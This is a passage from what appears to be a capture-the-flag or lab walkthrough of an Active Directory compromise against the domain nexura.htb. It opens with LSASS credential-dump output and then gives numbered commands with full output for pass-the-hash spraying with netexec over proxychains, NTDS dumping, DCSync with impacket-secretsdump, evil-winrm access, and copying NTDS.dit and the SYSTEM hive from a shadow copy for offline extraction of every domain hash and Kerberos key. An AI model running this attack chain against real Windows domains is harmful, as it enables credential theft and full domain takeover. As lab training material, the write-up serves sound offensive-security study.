         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 2556198 (00000000:00270126)
Session           : Interactive from 3
User Name         : DWM-3
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 2:42:54 PM
SID               : S-1-5-90-0-3
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 2555432 (00000000:0026fe28)
Session           : Interactive from 3
User Name         : UMFD-3
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 12/18/2026 2:42:54 PM
SID               : S-1-5-96-0-3
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 340219 (00000000:000530fb)
Session           : RemoteInteractive from 2
User Name         : stom
Domain            : NEXURA
Logon Server      : DC01
Logon Time        : 12/18/2026 1:01:09 PM
SID               : S-1-5-21-1333759777-277832620-2286231135-1106
        msv :
         [00000003] Primary
         * Username : stom
         * Domain   : NEXURA
         * NTLM     : 21ea958524cfd9a7791737f8d2f764fa
         * SHA1     : f2fc2263e4d7cff0fbb19ef485891774f0ad6031
         * DPAPI    : 06e85cb199e902a0145ff04963e7dd72
        tspkg :
        wdigest :
         * Username : stom
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : stom
         * Domain   : NEXURA.HTB
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 304204 (00000000:0004a44c)
Session           : Batch from 0
User Name         : stom
Domain            : NEXURA
Logon Server      : DC01
Logon Time        : 12/18/2026 1:01:06 PM
SID               : S-1-5-21-1333759777-277832620-2286231135-1106
        msv :
         [00000003] Primary
         * Username : stom
         * Domain   : NEXURA
         * NTLM     : 21ea958524cfd9a7791737f8d2f764fa
         * SHA1     : f2fc2263e4d7cff0fbb19ef485891774f0ad6031
         * DPAPI    : 06e85cb199e902a0145ff04963e7dd72
        tspkg :
        wdigest :
         * Username : stom
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : stom
         * Domain   : NEXURA.HTB
         * Password : calves-warp-learning1
        ssp :
        credman :

Authentication Id : 0 ; 997 (00000000:000003e5)
Session           : Service from 0
User Name         : LOCAL SERVICE
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               : S-1-5-19
        msv :
        tspkg :
        wdigest :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        kerberos :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 69301 (00000000:00010eb5)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               : S-1-5-90-0-1
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : 7bef0ee0b472d2c5805921324525f321
         * SHA1     : 6158a1877c4157ed624eb5c4d717e237525bbef1
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 33 3f 47 87 88 ef 02 f9 db 68 be 04 ae 0c 7a 44 7a 3e 65 34 e6 e0 12 cc 1e dc 04 49 7e c6 60 14 63 0d bc aa 97 21 d6 a6 21 7b 00 03 28 90 d9 8d 52 dc 22 2a 4b bc 66 1f d5 b7 1f fc f3 83 a1 af 87 07 24 76 9b 22 80 0f 0f 03 a4 02 a9 b5 37 9c 24 16 6f 63 ac 32 b9 33 81 1e 57 e0 29 92 10 67 d8 1b cc 65 81 b7 ed 92 4d 66 bd 4c d6 37 1a 8b 55 ab d5 71 97 9c d5 00 b2 3c b8 3d 76 d5 e2 42 41 e9 53 87 2e e6 9b f0 17 2f 57 e8 58 58 d1 f4 66 26 50 1e 6f ac 76 ef 4c f7 1e 16 35 c2 81 24 a5 f6 ac 2f 70 2a 68 e1 78 36 ab 52 d7 0d 47 f3 d4 dc 30 08 c6 fc 76 46 c0 08 12 8f 66 bd 3b 6e 71 79 33 30 20 39 84 5f ee c4 67 7a dd 12 b6 ed ad d9 35 ea 40 6d 05 1e 0e 49 f1 8c 83 e9 60 0b 24 d6 8c 7d e3 03 99 35 7c 10 91 8b 7b 3c 47 56
        ssp :
        credman :

Authentication Id : 0 ; 69283 (00000000:00010ea3)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               : S-1-5-90-0-1
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 39857 (00000000:00009bb1)
Session           : Interactive from 0
User Name         : UMFD-0
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               : S-1-5-96-0-0
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : JUMP01$
         * Domain   : nexura.htb
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :

Authentication Id : 0 ; 38721 (00000000:00009741)
Session           : UndefinedLogonType from 0
User Name         : (null)
Domain            : (null)
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               :
        msv :
         [00000003] Primary
         * Username : JUMP01$
         * Domain   : NEXURA
         * NTLM     : fb160b51fc98587c8a60b0656c95a96e
         * SHA1     : 0999401e786e81836da5ea58311e41f4b3f5c7b4
        tspkg :
        wdigest :
        kerberos :
        ssp :
        credman :

Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : JUMP01$
Domain            : NEXURA
Logon Server      : (null)
Logon Time        : 12/18/2026 1:00:29 PM
SID               : S-1-5-18
        msv :
        tspkg :
        wdigest :
         * Username : JUMP01$
         * Domain   : NEXURA
         * Password : (null)
        kerberos :
         * Username : jump01$
         * Domain   : NEXURA.HTB
         * Password : 14 15 dd eb cb 9b bf 80 ec f4 eb a0 7f 22 2a 2c 73 c9 00 f3 12 fa 93 b1 84 ab a6 c3 58 ad af 7a 21 fd 1d e9 28 02 aa 03 79 33 62 57 bd a3 b7 31 e4 6d 4b 2b d5 53 91 82 f9 f1 a8 8d ad 35 26 e5 72 6d 2e 71 0c eb 12 c1 2e 17 5c d6 32 a9 d4 55 71 6c 39 54 7c 13 4b d4 68 8e 46 71 ca 7c 8d 20 12 4d e6 ee d3 90 69 50 a9 6f 8b 0c ec 49 3b ec c8 95 79 8b 69 87 4d e2 77 9f f2 f9 56 45 92 ec 20 cb b6 5b 34 79 35 9b 95 83 d4 31 e5 92 3c f3 7d 6e 7a 85 81 f0 71 c2 48 83 f8 6c ed bc f2 9f 58 c7 5a c8 16 8c e3 c9 bf f9 6a c7 f6 dd 7e a2 d1 76 3f ee e7 80 02 03 18 52 4b 19 ef 31 3b a3 59 59 53 ad 60 0b 3c 2a 76 84 03 99 52 13 fc 2f 75 52 a0 6c 9b 70 8c bf 7c f1 61 c8 3a 61 f1 e8 87 ad 34 33 fa fc 1f 7f a2 19 d8 c7 64 db e9 7f
        ssp :
        credman :
```

harvested accounts from this lsass dump:

`bdavid:82c5ef7f2612567964070d04fe46a5d0`

`stom:21ea958524cfd9a7791737f8d2f764fa`

`hwilliam:f3ac86b290a51fb59a1a66f50b658e1f`

### netexec Hash Spraying

33. line the credentials up, matched.

```
cat lsass/dumpusers.txt && echo "---" && cat lsass/dumphashes.txt
```

output:
```
bdavid
hwilliam
stom
---
82c5ef7f2612567964070d04fe46a5d0
f3ac86b290a51fb59a1a66f50b658e1f
21ea958524cfd9a7791737f8d2f764fa
```

34. run a paired credential hash spray on `DC01`'s smb to discover valid credentials.

```
proxychains nxc smb 172.16.119.11 -u lsass/dumpusers.txt -H lsass/dumphashes.txt --no-bruteforce --continue-on-success
```

output:
```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:135  ...  OK
SMB         172.16.119.11   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:nexura.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                                                   
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
SMB         172.16.119.11   445    DC01             [+] nexura.htb\bdavid:82c5ef7f2612567964070d04fe46a5d0 
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
SMB         172.16.119.11   445    DC01             [+] nexura.htb\hwilliam:f3ac86b290a51fb59a1a66f50b658e1f 
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
SMB         172.16.119.11   445    DC01             [+] nexura.htb\stom:21ea958524cfd9a7791737f8d2f764fa (Pwn3d!)
```

found new `DC01` admin credentials; admin because of "(Pwn3d!)".

username: `stom`
hash: `21ea958524cfd9a7791737f8d2f764fa`

### netexec NTDS dumping

35. attempt to dump ntds hashes with `stom`'s nt hash.

```
proxychains nxc smb 172.16.119.11 -u stom -H 21ea958524cfd9a7791737f8d2f764fa --ntds
```

output:
```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:135  ...  OK
SMB         172.16.119.11   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:nexura.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                                                   
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:445  ...  OK
SMB         172.16.119.11   445    DC01             [+] nexura.htb\stom:21ea958524cfd9a7791737f8d2f764fa (Pwn3d!)
SMB         172.16.119.11   445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:9050  ...  172.16.119.11:49667  ...  OK
SMB         172.16.119.11   445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:36e09e1e6ade94d63fbcab5e5b8d6d23:::
SMB         172.16.119.11   445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         172.16.119.11   445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:11dee8f685882eb4f78a450291569bd0:::
SMB         172.16.119.11   445    DC01             nexura.htb\bdavid:1105:aad3b435b51404eeaad3b435b51404ee:82c5ef7f2612567964070d04fe46a5d0:::
SMB         172.16.119.11   445    DC01             nexura.htb\stom:1106:aad3b435b51404eeaad3b435b51404ee:21ea958524cfd9a7791737f8d2f764fa:::
SMB         172.16.119.11   445    DC01             nexura.htb\hwilliam:1107:aad3b435b51404eeaad3b435b51404ee:f3ac86b290a51fb59a1a66f50b658e1f:::
SMB         172.16.119.11   445    DC01             DC01$:1002:aad3b435b51404eeaad3b435b51404ee:552d83764f065595b2d10a26feb6a929:::
SMB         172.16.119.11   445    DC01             FILE01$:1108:aad3b435b51404eeaad3b435b51404ee:136211b4054fa4e6500ca5c349bbd5bb:::
SMB         172.16.119.11   445    DC01             JUMP01$:1109:aad3b435b51404eeaad3b435b51404ee:fb160b51fc98587c8a60b0656c95a96e:::
SMB         172.16.119.11   445    DC01             [+] Dumped 9 NTDS hashes to /home/kali/.nxc/logs/ntds/DC01_172.16.119.11_2026-12-18_175729.ntds of which 6 were added to the database
SMB         172.16.119.11   445    DC01             [*] To extract only enabled accounts from the output file, run the following command: 
SMB         172.16.119.11   445    DC01             [*] grep -iv disabled /home/kali/.nxc/logs/ntds/DC01_172.16.119.11_2026-12-18_175729.ntds | cut -d ':' -f1
```

### impacket-secretsdump NTDS secrets

36. dcsync - ask the dc to replicate secrets over the network.

```
proxychains impacket-secretsdump nexura.htb/stom@172.16.119.11 -hashes :21ea958524cfd9a7791737f8d2f764fa -just-dc-user Administrator
```

### PtH with evil-winrm

37. connect to `DC01` with evil-winrm.

```
proxychains evil-winrm -i 172.16.119.11 -u stom -H 21ea958524cfd9a7791737f8d2f764fa
```

output:
```
*Evil-WinRM* PS C:\Users\stom\Documents>
```

38. create a volume shadow copy of the `C:` drive.

```
*Evil-WinRM* PS C:\Users\stom\Documents> vssadmin create shadow /for=C:
```

output:
```
Successfully created shadow copy for 'C:\'
    Shadow Copy ID: {f1e0481e-9b46-4073-9378-10442e354c6c}
    Shadow Copy Volume Name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
```

39. copy `NTDS.dit` out of the snapshot to a folder somewhere.

```
*Evil-WinRM* PS C:\Users\stom\Documents> cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit C:\Users\stom\Desktop\ntds.dit
```

output:
```
1 file(s) copied.
```

40. save a copy of the system registry hive to decrypt password hashes stored in `NTDS.dit`.

```
*Evil-WinRM* PS C:\Users\stom\Documents> reg save hklm\system C:\Users\stom\Desktop\system.hive
```

output:
```
The operation completed successfully.
```

41. pull both files to kali.

```
*Evil-WinRM* PS C:\Users\stom\Desktop> download "C:/Users/stom/Desktop/ntds.dit"

*Evil-WinRM* PS C:\Users\stom\Desktop> download "C:/Users/stom/Desktop/system.hive"
```

output:
```
Info: Downloading C:/Users/stom/Desktop/ntds.dit to ntds.dit
                                        
Info: Download successful!
```

```
Info: Downloading C:/Users/stom/Desktop/system.hive to system.hive
                                        
Info: Download successful!
```

### impacket-secretsdump NTDS secrets (local)

42. extract usernames and hashes from `ntds.dit` (encrypted credentials) with `system.hive` (decryption key).

```
impacket-secretsdump -ntds ntds.dit -system system.hive LOCAL
```

output:
```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x76b4393403c75a0cb93633c17abf2778
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 9bf8b490fffee672ecfe3bc67e0daf69
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:36e09e1e6ade94d63fbcab5e5b8d6d23:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1002:aad3b435b51404eeaad3b435b51404ee:9d80cee28b2e985285a43a7c4eb3122c:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:11dee8f685882eb4f78a450291569bd0:::
nexura.htb\bdavid:1105:aad3b435b51404eeaad3b435b51404ee:82c5ef7f2612567964070d04fe46a5d0:::
nexura.htb\stom:1106:aad3b435b51404eeaad3b435b51404ee:21ea958524cfd9a7791737f8d2f764fa:::
nexura.htb\hwilliam:1107:aad3b435b51404eeaad3b435b51404ee:f3ac86b290a51fb59a1a66f50b658e1f:::
FILE01$:1108:aad3b435b51404eeaad3b435b51404ee:b7374a9de2bf6951a5c66a7675df7f2f:::
JUMP01$:1109:aad3b435b51404eeaad3b435b51404ee:7bef0ee0b472d2c5805921324525f321:::
[*] Kerberos keys from ntds.dit 
Administrator:aes256-cts-hmac-sha1-96:cd6a08bd2809d10a4bd3d41bc0e3ed0e21c7559961edc58209d190aaf9cb02a8
Administrator:aes128-cts-hmac-sha1-96:6743a42ac84aa2c5c1441aa64c03a3f0
Administrator:des-cbc-md5:5ec10792619bfb6e
DC01$:aes256-cts-hmac-sha1-96:65d7c07408d4b0ddc84232a1b168357201f8f12423306198f264a7bd1945a7ba
DC01$:aes128-cts-hmac-sha1-96:8c0d387a27efce25c95a4998d167dadd
DC01$:des-cbc-md5:575bb93bd9e31a34
krbtgt:aes256-cts-hmac-sha1-96:69e5591bfd4ca06737b9e29da1dc77611b1e33af7537bccbef3040c5d2ddc09f
krbtgt:aes128-cts-hmac-sha1-96:9ffbdd5ba3b47488803901aa70b331ee
krbtgt:des-cbc-md5:587c384a7a793e6d
nexura.htb\bdavid:aes256-cts-hmac-sha1-96:f7f6449b2788bf507230a6f6e79c5accf17b060dc7d50e2446d91397f8092dee
nexura.htb\bdavid:aes128-cts-hmac-sha1-96:921921f196fc51d33e9fb279345fb351
nexura.htb\bdavid:des-cbc-md5:520eb6dc0d51409d
nexura.htb\stom:aes256-cts-hmac-sha1-96:63486142af3957430832a4bdcc9e984ef4e397cf6c78a7bb5ab9adfb07ce22da
nexura.htb\stom:aes128-cts-hmac-sha1-96:c61d601cb033f183e25a135d3a396cad
nexura.htb\stom:des-cbc-md5:2f8f46c2fe49e6fe
nexura.htb\hwilliam:aes256-cts-hmac-sha1-96:6f098c0966f8a46698cd2d3b258856b26811bbd120dd0c6b6b62156035e4ebe9
nexura.htb\hwilliam:aes128-cts-hmac-sha1-96:2fb4de7ead6bc5f5e278596ba7f29be1
nexura.htb\hwilliam:des-cbc-md5:c1676b54e061c7ae
FILE01$:aes256-cts-hmac-sha1-96:ffaf60d490100bff3aa2becad0c14f6cbdc5316cebc62ecf1884fbd3218cb938
FILE01$:aes128-cts-hmac-sha1-96:f6f29e95a1e17053eb0b88a25d373bf9
FILE01$:des-cbc-md5:d6a1c72358e50bb6
JUMP01$:aes256-cts-hmac-sha1-96:9521aa66829ccb2e8263c0fd7ac25e909bba456a1474ecac6676ace5ce7a812b
JUMP01$:aes128-cts-hmac-sha1-96:37d4bc9e0e866864ab16a4d5d70f4b70
JUMP01$:des-cbc-md5:a715e9eaf761b083
[*] Cleaning up...
```